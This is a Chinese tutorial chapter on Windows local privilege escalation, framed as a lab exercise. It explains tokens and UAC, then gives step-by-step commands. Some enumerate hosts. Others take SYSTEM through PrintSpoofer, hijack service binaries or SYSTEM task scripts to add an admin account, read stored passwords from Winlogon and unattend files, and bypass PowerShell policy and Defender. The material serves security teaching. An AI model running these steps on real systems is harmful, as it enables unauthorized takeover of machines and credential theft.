权限
========================================

本节导学
----------------------------------------

学完本节，你能解释"为什么在管理员组里却不是管理员"，能按五类提权面逐项检查一台 Windows 主机，并对每一类给出可复现的检查命令和判据。前置知识是 ``basic/os`` 里的进程与账户概念，以及 ``windows/info`` 的枚举清单。真实工作中，Windows 本地提权九成靠配置错误而不是内核漏洞，会判断优先级比会背 exp 更重要。

原理
----------------------------------------

Windows 的权限不是挂在用户名上，而是挂在"访问令牌"上。用户登录时，系统生成一个令牌，里面记录用户 SID、所属组的 SID 列表和一组特权。进程启动时继承发起者的令牌，此后所有权限判断都只看这个令牌。

UAC 在这里插了一刀：管理员组的用户登录后，系统同时准备两个令牌，一个是完整令牌，一个是把管理员组标记为"仅拒绝"的过滤令牌，默认给的是过滤令牌。所以"我是管理员"与"当前进程是管理员"是两件事。判断标准是完整性级别：``Medium`` 表示过滤令牌，``High`` 表示完整令牌。

可以类比成公司门禁：员工卡上有"部门经理"字样，但每天拿的是访客卡，能进大厅不能进机房；需要进机房时要单独刷一次授权，那次刷卡就是 UAC 提示。

因果链是这样的：只要存在"高完整性进程引用了低权限用户可写的资源"，就存在提权机会。服务二进制路径、DLL 搜索顺序、计划任务脚本、可写的安装目录，本质都是同一件事的不同表现形态。

分类与判断
----------------------------------------

- 配置错误类：某个以高权限运行的进程加载了用户可写的文件，判据是"可写路径 + 高权限执行者"同时成立。
- 服务类：服务二进制路径未加引号、路径目录可写、服务权限允许改配置，判据是 ``sc qc`` 与 ``icacls`` 的结果。
- 计划任务类：任务以 SYSTEM 运行且脚本位于可写目录，判据是 ``schtasks /query /v`` 里的"运行身份"与"要运行的任务"。
- 驱动类：已加载的第三方驱动版本老、存在已知漏洞或签名策略宽松，判据是 ``driverquery /v`` 与驱动文件签名信息。
- 令牌窃取类：当前令牌含 ``SeImpersonate``、``SeAssignPrimaryToken``、``SeDebug`` 等特权，判据是 ``whoami /priv``。
- 内核类：系统版本对应公开的本地提权 CVE，判据是补丁号比对，风险最高、优先级最低。

前置知识速查
----------------------------------------

- 令牌全貌：``whoami /all`` 一次给出用户、组、特权与完整性级别。
- 服务配置：``sc qc SERVICE_NAME`` 显示二进制路径、启动账户与依赖。
- 目录权限：``icacls "C:\ProgramData\APP"`` 显示谁可写，``(F)`` 表示完全控制。
- 有效权限：``accesschk64.exe -uwcqv "Users" *`` 直接列出普通用户能改的服务。
- 自动启动点：``autorunsc64.exe -a * -s`` 列出全部自启动项及其签名状态。

环境准备
----------------------------------------

- 靶场：Windows 10 虚拟机，建一个普通用户 ``USER``，密码记作 ``PASS``，另存一份干净快照。
- 工具：``winPEASx64.exe``、``PowerUp.ps1``、``accesschk64.exe``、``sigcheck64.exe``、``Procmon64.exe``。
- 观测：开启 Sysmon 并加载默认规则，用来对照自己每一步产生的进程创建事件。
- 前提：全部检查先用普通用户做一遍，确认哪些结果是"没权限看"而不是"不存在"。

分步实操
----------------------------------------

第一步：确认令牌与完整性级别
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

先回答"我现在到底是什么身份"。

::

    whoami /all
    whoami /priv
    whoami /groups | findstr /i "Mandatory Label"

应看到：``Mandatory Label\Medium Mandatory Level`` 说明是过滤令牌；``whoami /priv`` 中若 ``SeImpersonatePrivilege`` 状态为 ``Enabled``，说明当前身份已经可以借他人令牌执行，直接跳到第六步。

第二步：找可写的高权限执行点
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

配置错误类的核心是"谁能写、谁来执行"，两个条件都要拿到证据。

::

    icacls "C:\ProgramData" 
    icacls "C:\Program Files\APP" 
    accesschk64.exe -uwdq "C:\ProgramData" "C:\Program Files"
    wmic service get Name,PathName,StartName,StartMode | findstr /i "Auto"

应看到：``accesschk`` 输出里出现 ``RW`` 或 ``F`` 且路径属于某个以 ``LocalSystem`` 启动的服务，即命中；``wmic`` 结果中路径含空格却没有引号的行，是可以直接劫持的形态。

第三步：服务类提权
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    sc qc SERVICE_NAME
    sc query SERVICE_NAME
    accesschk64.exe -uwcqv "Users" *
    reg query "HKLM\SYSTEM\CurrentControlSet\Services\SERVICE_NAME"

应看到：``SERVICE_START_NAME`` 为 ``LocalSystem``，而 ``BINARY_PATH_NAME`` 指向用户可写目录时，把该目录下的可执行文件替换为自己的程序，重启服务即可拿到 SYSTEM。若 ``accesschk`` 显示对服务对象有 ``SERVICE_CHANGE_CONFIG``，则可以直接改路径，不必等目录权限。

判据：服务能以 SYSTEM 启动，并且"改二进制"或"改目录内容"至少有一条可做到。

第四步：计划任务类提权
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    schtasks /query /fo LIST /v | findstr /i /c:"TaskName" /c:"Run As User" /c:"Task To Run"
    icacls "C:\ProgramData\Tasks"
    Get-ScheduledTask | Where-Object { $_.Principal.UserId -like "*SYSTEM*" }

应看到：``Run As User`` 是 ``SYSTEM`` 而 ``Task To Run`` 指向普通用户可写的脚本或 exe，即命中。把脚本内容替换成添加管理员账号的命令，等下一次触发时间到即可。

第五步：驱动与签名
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    driverquery /v
    sigcheck64.exe -e -s -h "C:\Windows\System32\drivers"
    Get-CimInstance Win32_PnPSignedDriver | Select-Object DeviceName,DriverVersion

应看到：存在无签名或签名者陌生的第三方驱动，且版本明显偏旧，就是候选。注意：驱动类利用会直接蓝屏，必须先在快照环境验证。

第六步：令牌窃取
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    whoami /priv
    # 有 SeImpersonate 时，用 potato 系列或 printspoofer 在本地把 SYSTEM 令牌抢过来
    PrintSpoofer64.exe -i -c "cmd /c whoami"

应看到：返回 ``nt authority\system``，说明令牌窃取成功。判据是"存在特权 + 存在可触发的本地服务"，缺一不可；Windows 服务账户与 IIS 应用池默认具备该特权。

第七步：用工具提速
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

手工检查是为了理解判据，批量检查交给工具。

::

    .\winPEASx64.exe quiet servicesinfo userinfo
    powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"

应看到：``winPEAS`` 用颜色标出 ``ServicePath`` 类问题；``PowerUp`` 的 ``Invoke-AllChecks`` 会直接给出 ``Modifiable Service`` 与利用建议。工具的结论必须回到 ``sc qc`` 与 ``icacls`` 手工复核，否则容易误判。

第八步：凭证位置
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    cmdkey /l
    reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
    dir C:\Windows\Panther /s /b

应看到：``DefaultPassword`` 明文、无人值守文件中的口令段，都是无需提权就能拿到的额外身份。若已拿到本地管理员，再考虑内存凭据与 SAM，见 ``windows/domain/attack`` 与 ``windows/trace``。

验证与判读
----------------------------------------

- 成功判据：新起的进程 ``whoami`` 返回 ``nt authority\system`` 或目标管理员账号，且不留残留服务与临时文件。
- 失败先查三件事：服务是否真的重启（``sc query`` 看 ``STATE``）；替换的文件是否被杀软拦截；路径引号与空格是否按预期解析。
- 若命令能执行但拿不到 SYSTEM，检查触发方式：计划任务需要等触发时间，服务需要 ``sc stop`` 与 ``sc start`` 成对执行。
- 若工具报"未发现"，先确认是否被完整令牌限制，例如缺 ``SeDebug`` 时读不到某些进程信息。

常见坑
----------------------------------------

- 改完服务二进制却重启失败：现象是服务停在 ``START_PENDING``，原因是路径里少了引号导致参数错位。
- ``accesschk`` 显示可写但利用无效：现象是替换后无效，原因是杀软回滚或服务有文件完整性校验。
- 计划任务改脚本没反应：现象是内容不生效，原因是任务运行的是缓存副本或路径被重定向。
- 内核 exp 一跑就蓝屏：现象是机器重启，原因是版本与补丁不匹配，务必先比对补丁号。
- UAC 提示反复出现：现象是每次都要点确认，原因是进程未使用完整令牌，而非权限不足。

练习
----------------------------------------

1. 在一台普通 Windows 10 上，用 ``whoami /all`` 说明过滤令牌与完整令牌的三处差异。
2. 找到一个"以 SYSTEM 运行且目录可写"的服务，写出完整利用步骤并对每一步标注日志留痕。
3. 用 ``accesschk64.exe`` 列出普通用户可改配置的服务，挑一个改路径并在快照里验证。
4. 复现一个计划任务提权：任务以 SYSTEM 运行、脚本在可写目录，触发后验证返回身份。
5. 综合题：在启用 Defender 的机器上完成任意一类提权，先用 ``Set-MpPreference`` 之外的思路绕过，再说明为什么关闭实时保护不是可交付的手法。

小结
----------------------------------------

原理是"高完整性进程引用低权限可写资源"，判据是"可写路径 + 高权限执行者"，动作是先手工确认再交给工具批量核对。修复永远比利用简单：收紧目录 ACL、给服务路径加引号、按需授予特权。

参考链接
----------------------------------------

- `Windows 访问控制与令牌 <https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens>`_
- `PowerUp <https://github.com/PowerShellMafia/PowerSploit>`_
- `PEASS-ng / winPEAS <https://github.com/peass-ng/PEASS-ng>`_
- `LOLBAS 原生二进制利用清单 <https://lolbas-project.github.io/>`_